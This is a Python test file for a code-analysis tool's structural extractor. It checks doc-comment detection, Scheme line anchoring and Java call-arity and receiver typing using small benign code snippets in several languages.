# ==============================================================================
# The corpus sweep found split_positional_comment_stream's blank-stream
# fallback was load-bearing for recursive_block (rust/scala/swift),
# recursive_block_haskell (haskell), recursive_block_lisp (scheme), and perl's
# own POD convention -- is_documented could structurally never fire for any of
# them. These tests lock in the real positional passes that replaced that
# fallback (_positional_nested_comments, _positional_perl_comments).
# powershell/embedded_syntax needed no new code -- embedded_syntax was never
# excluded from the generic REGEX_MATRIX dispatch branch -- so its test below
# only guards that continuing to work, not a fix.


def test_detector_is_documented_recursive_block_rust():
    """rust (recursive_block): a `///` block directly above `fn` sets
    is_documented; the same block sitting 6+ lines above (outside k=5) does
    not."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "/// Adds two numbers.\n"
        "pub fn add_two(a: i32, b: i32) -> i32 {\n"
        "    a + b\n"
        "}\n"
        "\n"
        "/// Far comment.\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "pub fn far_func(a: i32) -> i32 {\n"
        "    a\n"
        "}\n"
    )
    refraction = prism.split_streams(code, "rust")
    positional = prism.split_positional_comment_stream(code, "rust")
    result = StructuralExtractor("rust", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    assert found["add_two"]["is_documented"] is True
    assert found["far_func"]["is_documented"] is False


def test_detector_is_documented_recursive_block_haskell():
    """haskell (recursive_block_haskell): a `-- |` line directly above a
    type signature sets is_documented; the same comment 6+ lines above does
    not."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "-- | Adds two numbers.\n"
        "addTwo :: Int -> Int -> Int\n"
        "addTwo a b = a + b\n"
        "\n"
        "-- | Far comment.\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "farFunc :: Int -> Int\n"
        "farFunc x = x\n"
    )
    refraction = prism.split_streams(code, "haskell")
    positional = prism.split_positional_comment_stream(code, "haskell")
    result = StructuralExtractor("haskell", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    assert found["addTwo"]["is_documented"] is True
    assert found["farFunc"]["is_documented"] is False


def test_detector_is_documented_recursive_block_lisp_scheme():
    """scheme (recursive_block_lisp): a `;;;` comment (the doc rule's own
    marker -- a bare `;;` does not match it) immediately above a `define`
    sets is_documented; the same marker pushed several lines above the
    define (so its own positional match no longer lands inside the header
    window) does not.

    Uses two separate single-`define` snippets. The "far" case puts the blank
    gap BETWEEN the doc comment and the `define` (not before the comment): the
    #2933 slicer fix now anchors each `define` at its own line, so the comment
    is "far" only when it is genuinely >k=5 lines above the real form. (Before
    #2933 this test leaned on the anchor bug -- the define reported start_line
    1 regardless of position, which is exactly the defect #2933 fixed.)
    """
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    def documented(code: str) -> bool:
        refraction = prism.split_streams(code, "scheme")
        positional = prism.split_positional_comment_stream(code, "scheme")
        result = StructuralExtractor("scheme", LANGUAGE_DEFINITIONS).splice(
            code_stream=refraction["code_stream"],
            comment_stream=refraction["comment_stream"],
            raw_content=code,
            positional_comment_stream=positional,
        )
        return result["functions"][0]["is_documented"]

    assert documented(";;; probe globals\n(define (probe-globals) 1)\n") is True
    assert documented(";;; far comment\n\n\n\n\n\n\n(define (probe-globals) 1)\n") is False


def test_detector_scheme_start_line_multi_declaration_2933():
    """scheme (recursive_block_lisp): every `define` reports the start_line/
    end_line/loc of its OWN form, not an anchor dragged up into the preceding
    blank/comment lines.

    Regression guard for #2933: scheme's func_start leads with `^[ \\t\\n]*`
    under re.M, whose newline-inclusive class used to make _slice_by_braces
    anchor at match.start() -- the top of the whitespace run before `(define`.
    That reported the first form at line 1 and every later form shifted early
    by the size of its leading gap (measured before the fix on this exact
    source: add=1, mul=6, square=11). The Mode-B anchor now advances to the
    outer paren, so each form lands on its real line. Function COUNT is
    unchanged -- only the line numbers move.
    """
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        ";; file header\n"  # 1
        "\n"  # 2
        ";;; adder\n"  # 3
        "(define (add a b)\n"  # 4  <- add starts here
        "  (+ a b))\n"  # 5  <- add ends here
        "\n"  # 6
        "\n"  # 7
        ";;; multiplier\n"  # 8
        "(define (mul a b)\n"  # 9  <- mul starts here
        "  (* a b))\n"  # 10 <- mul ends here
        "\n"  # 11
        "(define (square x)\n"  # 12 <- square starts here
        "  (mul x x))\n"  # 13 <- square ends here
    )
    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    refraction = prism.split_streams(code, "scheme")
    positional = prism.split_positional_comment_stream(code, "scheme")
    result = StructuralExtractor("scheme", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    # All three forms are still extracted (count unchanged by the fix).
    assert set(found) == {"add", "mul", "square"}

    expected = {
        "add": (4, 5),
        "mul": (9, 10),
        "square": (12, 13),
    }
    for name, (start, end) in expected.items():
        assert found[name]["start_line"] == start, (name, found[name]["start_line"])
        assert found[name]["end_line"] == end, (name, found[name]["end_line"])
        assert found[name]["loc"] == end - start + 1


def test_detector_scheme_start_line_char_literal_balance_2933():
    """scheme (recursive_block_lisp): a `#\\(` / `#\\)` char literal and a `)`
    inside a string in the body do not derail the #2933 anchor or the form's
    balanced end -- the outer-paren anchor lands on the real `(define`, and
    _find_balanced_end still bounds the whole form. Covers the one residual
    Mode-B edge the anchor fix relies on (leading region is whitespace, so the
    first `(` found is always the form's own opener, never a body char-literal
    paren)."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        ";; header comment\n"  # 1
        "\n"  # 2
        "(define (paren-char)\n"  # 3  <- starts here
        "  (let ((open #\\()\n"  # 4  #\( char literal
        "        (close #\\)))\n"  # 5  #\) char literal
        '    (string-append "a)b" (string open close))))\n'  # 6  ) inside a string; ends here
    )
    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    refraction = prism.split_streams(code, "scheme")
    positional = prism.split_positional_comment_stream(code, "scheme")
    result = StructuralExtractor("scheme", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    assert "paren-char" in found
    fn = found["paren-char"]
    assert fn["start_line"] == 3, fn["start_line"]
    assert fn["end_line"] == 6, fn["end_line"]
    assert fn["loc"] == 4


def test_detector_is_documented_perl_pod():
    """perl: a POD block (`=head1 ... =cut`) ending <=5 lines above a `sub`
    sets is_documented -- POD was never stripped into comment_stream at all
    (perl.py's own "Known remaining gap, not fixed here" note), so this is
    exercised entirely through the new positional pass. The same block
    pushed further above the `sub` does not."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "=head1 NAME\n"
        "\n"
        "add - adds two numbers\n"
        "\n"
        "=cut\n"
        "\n"
        "sub add {\n"
        "    return 1;\n"
        "}\n"
        "\n"
        "=head1 NAME\n"
        "\n"
        "far sub\n"
        "\n"
        "=cut\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "sub far_sub {\n"
        "    return 1;\n"
        "}\n"
    )
    refraction = prism.split_streams(code, "perl")
    positional = prism.split_positional_comment_stream(code, "perl")
    result = StructuralExtractor("perl", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    assert found["add"]["is_documented"] is True
    assert found["far_sub"]["is_documented"] is False


def test_detector_is_documented_powershell_embedded_syntax():
    """powershell (embedded_syntax): a `<# .SYNOPSIS ... #>` help block
    directly above a function sets is_documented; the same block 6+ lines
    above does not. No new dispatch branch was needed for this family --
    `embedded_syntax` was never excluded from the generic REGEX_MATRIX
    positional path -- this only guards that continuing to work."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "<#\n"
        ".SYNOPSIS\n"
        "Adds two numbers.\n"
        "#>\n"
        "function Add-Two {\n"
        "    param($a, $b)\n"
        "    return $a + $b\n"
        "}\n"
        "\n"
        "<#\n"
        ".SYNOPSIS\n"
        "Far function.\n"
        "#>\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "function Far-Func {\n"
        "    return 1\n"
        "}\n"
    )
    refraction = prism.split_streams(code, "powershell")
    positional = prism.split_positional_comment_stream(code, "powershell")
    result = StructuralExtractor("powershell", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    assert found["Add-Two"]["is_documented"] is True
    assert found["Far-Func"]["is_documented"] is False


def test_detector_is_documented_powershell_undelimited_doc_marker_in_code():
    """powershell: the real keyword-rosetta corpus shape
    (data/powershell/main.ps1) is NOT a `<# ... #>` block at all -- its
    `.SYNOPSIS` plant line carries no `#`/`<#`/`#>` delimiter whatsoever, so
    it sits in `code_stream`, never `comment_stream`. Confirmed against the
    real corpus file this test mirrors: `equations["doc"]` was already 1
    for that file before #2908 (`coding_analysis`'s generic per-rule loop
    runs the `doc` pattern against every segment of `code_stream` too, with
    no comment-vs-code distinction -- `comment_analysis` is not its only
    source), so a positional pass that only ever scanned the comment surface
    structurally could not agree with the file-level count it is the
    per-unit form of. `splice()` now also scans `code_stream` (itself
    already line-aligned with the original file, the same way
    `positional_comment_stream` is) for `doc`-rule matches. A first version
    of this test used a `<# .SYNOPSIS ... #>` block, which passed while the
    real corpus file failed -- see test_detector_is_documented_powershell_
    embedded_syntax above for that (still valid, still real) block-comment
    shape; this test is the one that actually tracks the corpus."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    def documented(code: str) -> bool:
        refraction = prism.split_streams(code, "powershell")
        positional = prism.split_positional_comment_stream(code, "powershell")
        result = StructuralExtractor("powershell", LANGUAGE_DEFINITIONS).splice(
            code_stream=refraction["code_stream"],
            comment_stream=refraction["comment_stream"],
            raw_content=code,
            positional_comment_stream=positional,
        )
        return {fn["name"]: fn for fn in result["functions"]}["probe_dispatch"]["is_documented"]

    # The real corpus shape, verbatim: a bare, undelimited `.SYNOPSIS` line
    # sandwiched between two real `#` comments, 4 lines above the function.
    near = (
        "# keyword rosetta control shell: powershell / main\n"
        "# Author: keyword-rosetta generator\n"
        ".SYNOPSIS\n"
        "# decoy: this suite never invokes iex words outside prose\n"
        ". ./a.ps1\n"
        "\n"
        "function probe_dispatch {\n"
        "    param($argv)\n"
        "    probe_branch\n"
        "}\n"
    )
    assert documented(near) is True

    # Same undelimited marker, pushed 6+ lines above (outside k=5).
    far = ".SYNOPSIS\n\n\n\n\n\nfunction probe_dispatch {\n    param($argv)\n}\n"
    assert documented(far) is False


def test_call_arity_counts_top_level_arguments():
    """#3835: the argument count of a call, for choosing among java overloads --
    commas inside nested calls, lambdas, initializers and generic type arguments
    do not count; a `<` comparison is not a type argument list."""
    from gitgalaxy.core.detector import _call_arity

    cases = {
        "f()": 0,
        "f( )": 0,
        "f(a)": 1,
        "f(g(a, b), c)": 2,
        "f(new HashMap<String, Integer>(), x)": 2,
        "f(Map.<K, V>of(k, v))": 1,
        "f(i < n, x)": 2,
        "f(x -> { a(1, 2); }, y)": 2,
        "f(new int[]{1, 2, 3})": 1,
        "f(a,\n  b,\n  c)": 3,
        "Box<>(a, b)": 2,
        "f": None,  # no argument list: a field or a declaration
        "f::g": None,  # a method reference is not a call
    }
    for src, want in cases.items():
        name = src.split("(")[0].split("<")[0].split(":")[0]
        assert _call_arity(src, len(name)) == want, src


def test_detector_java_records_receiver_types():
    """Java receiver typing: a parameter, a local, a `for` variable, `var x = new T(`
    and a field (bare or `this.`) name their class; an array and an undeclared name
    (#8161: also one only other methods declare) do not."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "class A {\n"
        "  private final LinkedTreeMap<String, JsonElement> members = new LinkedTreeMap<>();\n"
        "  private Gson gson;\n"
        "  void run(JsonReader in, Foo[] xs) {\n"
        "    Map.Entry<String, List<Integer>> e = null;\n"
        "    var w = new JsonWriter(out);\n"
        "    for (JsonElement el : list) { el.getAsInt(); }\n"
        "    in.peek(); xs.clone(); e.getKey(); w.flush(); members.get(1); this.gson.toJson(1);\n"
        "    gson.toJson(2); other.go(); twice.go();\n"
        "  }\n"
        "  void b() { Foo twice = null; }\n"
        "  void c() { Bar twice = null; }\n"
        "}\n"
    )
    detector = StructuralExtractor("java", LANGUAGE_DEFINITIONS)
    sats, _ = detector._slice_by_braces(code, "java", LANGUAGE_DEFINITIONS["java"]["rules"], 0, {})
    (run,) = [s for s in sats if s["name"] == "run"]
    assert run["calls_out_receiver_types"] == {
        "in": "JsonReader",
        "xs": "",
        "e": "Map.Entry",
        "w": "JsonWriter",
        "el": "JsonElement",
        "members": "LinkedTreeMap",
        "this.gson": "Gson",
        "gson": "Gson",
        # #8161: `twice` is a local of OTHER methods, not a field: no type, not even the "" of a clash
    }


def test_detector_java_records_call_site_arities():
    """#3835: java records, per callee, the distinct argument counts it is called
    with; languages without `calls_out_arities` record none."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        'class A {\n  void run(String s) {\n    helper(1); helper("a", 2); helper(3); System.out.println(s);\n  }\n}\n'
    )
    detector = StructuralExtractor("java", LANGUAGE_DEFINITIONS)
    sats, _ = detector._slice_by_braces(code, "java", LANGUAGE_DEFINITIONS["java"]["rules"], 0, {})
    (run,) = [s for s in sats if s["name"] == "run"]
    assert run["calls_out_arities"] == {"helper": [1, 2], "println": [1]}
    assert run["args"] == 1

    c_detector = StructuralExtractor("c", LANGUAGE_DEFINITIONS)
    c_sats, _ = c_detector._slice_by_braces(
        "int f(void) {\n  g(1, 2);\n  return 1;\n}\n", "c", LANGUAGE_DEFINITIONS["c"]["rules"], 0, {}
    )
    assert c_sats and all(not s.get("calls_out_arities") for s in c_sats)


def test_detector_function_hit_vector_attributes_comment_signals():
    """Comment-stream signals (`dead_code`, `doc`, `ownership`, `planned_debt`,
    `fragile_debt`, `spec_exposure`) inside a function's span (or header window
    for `doc`) must be attributed to that function's `hit_vector` via
    `positional_comment_stream`, without altering `keyword_density`."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "/**\n"
        " * @brief Reset state.\n"
        " */\n"
        "int alpha(int x) {\n"
        "    // @author Alice\n"
        "    // TODO: refactor this path\n"
        "    // FIXME: race condition under load\n"
        "    // [SPEC-101]\n"
        "    // if (x > 0) return 1;\n"
        "    if (x < 0) {\n"
        "        return -1;\n"
        "    }\n"
        "    return x;\n"
        "}\n"
        "\n"
        "int beta(int y) {\n"
        "    return y;\n"
        "}\n"
    )
    refraction = prism.split_streams(code, "c")
    positional = prism.split_positional_comment_stream(code, "c")
    detector = StructuralExtractor("c", LANGUAGE_DEFINITIONS)

    res_no_pos = detector.splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream="",
    )
    res_with_pos = detector.splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )

    alpha_no_pos = {f["name"]: f for f in res_no_pos["functions"]}["alpha"]
    by_name = {f["name"]: f for f in res_with_pos["functions"]}
    alpha = by_name["alpha"]
    beta = by_name["beta"]

    assert alpha["hit_vector"].get("doc", 0) == 1
    assert alpha["hit_vector"].get("ownership", 0) == 1
    assert alpha["hit_vector"].get("planned_debt", 0) == 1
    assert alpha["hit_vector"].get("fragile_debt", 0) == 1
    assert alpha["hit_vector"].get("spec_exposure", 0) == 1
    assert alpha["hit_vector"].get("dead_code", 0) == 1
    assert alpha["keyword_density"] == alpha_no_pos["keyword_density"]

    for key in ("doc", "ownership", "planned_debt", "fragile_debt", "spec_exposure", "dead_code"):
        assert beta["hit_vector"].get(key, 0) == 0


# ==============================================================================
# has_header_comment (docs/risk_documentation_contract.md §8)
# ==============================================================================
def _header_flags(lang, code):
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    streams = prism.split_streams(code, lang)
    result = StructuralExtractor(lang, LANGUAGE_DEFINITIONS).splice(
        streams["code_stream"],
        streams["comment_stream"],
        raw_content=code,
        positional_comment_stream=prism.split_positional_comment_stream(code, lang),
    )
    return {f["name"]: (f.get("is_documented"), f.get("has_header_comment")) for f in result["functions"]}


_C_HEADER_FIXTURE = """/***************************************************************************
 * Copyright (C) Daniel Stenberg
 * SPDX-License-Identifier: curl
 ***************************************************************************/
static int first_after_license(void)
{
  return 0;
}

/* Curl_altsvc_parse() takes an incoming alt-svc response header and stores
   the data correctly in the cache. */
static CURLcode
Curl_altsvc_parse(int a)
{
  return 0;
}

/* ---------------- helpers ---------------- */
int divider(void)
{
  return 1;
}

/* x */
int short_note(void)
{
  return 1;
}

/* if (x) { return 1; } */
int dead_above(void)
{
  return 1;
}

/**
 * @brief Doxygen documented function here.
 */
int doxy(void)
{
  return 1;
}

int bare(void)
{
  return 1;
}
int trailing(void) /* a trailing note is not a header comment at all */
{
  return 2;
}
// Line comment explaining the next function's purpose.
// Second line of that explanation.
int linecomments(void)
{
  return 3;
}
"""


@pytest.mark.parametrize(
    "name, expected",
    [
        ("Curl_altsvc_parse", (False, True)),  # plain /* */ over a return-type line: header, not Doxygen
        ("linecomments", (False, True)),  # a // run
        ("doxy", (True, True)),  # Doxygen is a header comment too
        ("first_after_license", (False, False)),  # license block
        ("divider", (False, False)),  # punctuation divider
        ("short_note", (False, False)),  # too short to explain anything
        ("dead_above", (False, False)),  # commented-out code (c dead_code rule)
        ("bare", (False, False)),
        ("trailing", (False, False)),  # previous line is code
    ],
)
def test_has_header_comment_c(name, expected):
    assert _header_flags("c", _C_HEADER_FIXTURE)[name] == expected


def test_has_header_comment_python_hash_comment_not_docstring():
    code = (
        "# Compute the totals for every account in the ledger.\n"
        "def totals(x):\n    return x\n\n"
        'def bare(x):\n    """Docstring here."""\n    return x\n'
    )
    assert _header_flags("python", code) == {"totals": (False, True), "bare": (True, False)}


def test_has_header_comment_license_filter_needs_a_license_shape():
    code = (
        "/* Prints a copyright notice in the command-line help with colored text. */\n"
        "void print_help_copyright(void)\n{\n}\n\n"
        "/* Copyright (C) 2004 Example Authors. All rights reserved. */\n"
        "void licensed(void)\n{\n}\n"
    )
    flags = _header_flags("c", code)
    assert flags["print_help_copyright"] == (False, True), "the word 'copyright' in prose is not a license"
    assert flags["licensed"] == (False, False)


def test_has_header_comment_two_word_explanation_counts():
    code = "/* Compress 512 bits */\nstatic void sha256_compress(void)\n{\n}\n"
    assert _header_flags("c", code)["sha256_compress"] == (False, True)


def test_c_docstring_stops_at_a_directive_that_ends_in_a_comment():
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = "/* Explains the helper below. */\n#endif /* USE_UNIX_SOCKETS */\n\nint helper(void)\n{\n  return 0;\n}\n"
    result = StructuralExtractor("c", LANGUAGE_DEFINITIONS).splice(code, "", raw_content=code)
    doc = {f["name"]: f.get("docstring", "") for f in result["functions"]}["helper"]
    assert "#endif" not in doc, f"a #endif line is a directive, not documentation: {doc!r}"


def test_has_header_comment_steps_over_the_units_own_prototype():
    # curl: a doc comment, the UNITTEST forward declaration, then the definition.
    code = (
        "/*\n * Return TRUE iff one or more headers with the given name exist.\n */\n"
        "UNITTEST bool dynhds_contains(struct dynhds *dynhds,\n"
        "                              const char *name, size_t namelen);\n"
        "UNITTEST bool dynhds_contains(struct dynhds *dynhds,\n"
        "                              const char *name, size_t namelen)\n{\n  return 0;\n}\n"
        "\n/* Explains the helper below. */\nint other_decl(void);\n"
        "int helper(void)\n{\n  return 1;\n}\n"
    )
    flags = _header_flags("c", code)
    assert flags["dynhds_contains"] == (False, True), "its own prototype sits between the comment and the body"
    assert flags["helper"] == (False, False), "another function's prototype still ends the walk"


def test_has_header_comment_rejects_a_trailing_comment_tail():
    code = (
        "#define MAX_PROTOSTRING (MAX_PROTOS * 11)  /* Room for MAX_PROTOS number of\n"
        "                                              10-chars proto names. */\n"
        "\n"
        "int proto2num(const char *str)\n{\n  return 0;\n}\n"
    )
    assert _header_flags("c", code)["proto2num"] == (False, False)


def test_has_header_comment_after_a_closed_trailing_comment():
    code = "int a(void)\n{\n  return 0;\n}  /* end of a */\n/* Explains what b computes. */\nint b(void)\n{\n  return 1;\n}\n"
    assert _header_flags("c", code)["b"] == (False, True)


def test_has_header_comment_spans_a_blank_line_inside_the_block():
    code = (
        "/* Clear the bitset, making it empty.\n\n   @unittest 3213\n */\n"
        "UNITTEST void uint32_spbset_clear(struct uint32_spbset *bset);\n"
        "UNITTEST void uint32_spbset_clear(struct uint32_spbset *bset)\n{\n}\n"
    )
    assert _header_flags("c", code)["uint32_spbset_clear"] == (False, True)
